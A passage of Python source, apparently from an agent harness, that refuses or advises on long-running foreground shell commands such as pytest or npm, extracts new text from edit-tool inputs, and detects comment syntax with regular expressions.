        import re as _re

        lower = command.lower()
        matched = False
        for pattern in self._LONG_RUNNING_BASH_PATTERNS:
            if _re.search(pattern, lower):
                matched = True
                break
        if not matched:
            return default

        if timeout_cap_seconds is None:
            return {
                "allowed": True,
                "reason": "",
                "advisory": (
                    "Long-running command: set run_in_background=true on "
                    "Bash so the agent stays responsive while the job "
                    "runs; you'll get a completion notification."
                ),
            }
        return {
            "allowed": False,
            "reason": (
                f"Foreground long-running command refused — dashboard "
                f"cap is {timeout_cap_seconds}s and this command "
                f"matches a family that routinely exceeds it (pytest, "
                f"npm/pip/yarn/cargo/docker). Pass run_in_background="
                f"true on Bash, or narrow the scope (specific test "
                f"file, single package) so it fits."
            ),
            "advisory": "",
        }

    @staticmethod
    def _extract_edit_text(tool_input: dict[str, object]) -> str:
        candidates = (
            "new_string",
            "new_str",
            "new_content",
            # ai_replace(mode='anchor') carries its new text as
            # `replacement`, mode='symbol' as `new_body`. Omitting them
            # silenced the comment nudge on two of the four edit modes.
            "replacement",
            "new_body",
            "content",
        )
        for key in candidates:
            value = tool_input.get(key)
            if isinstance(value, str) and value:
                return value
        edits = tool_input.get("edits")
        if isinstance(edits, list):
            collected: list[str] = []
            for edit in edits:
                if isinstance(edit, dict):
                    for key in candidates:
                        value = edit.get(key)
                        if isinstance(value, str) and value:
                            collected.append(value)
                            break
            if collected:
                return "\n".join(collected)
        return ""

    @staticmethod
    def _contains_comment_syntax(text: str) -> bool:
        import re as _re

        patterns = (
            _re.compile(r"(?m)^\s*#(?!!)"),
            _re.compile(r"(?m)^\s*//"),
            _re.compile(r"/\*"),
            _re.compile(r'(?m)^\s*"""'),
            _re.compile(r"(?m)^\s*'''"),
            _re.compile(r"(?m)^\s*<!--"),
        )
        return any(p.search(text) for p in patterns)
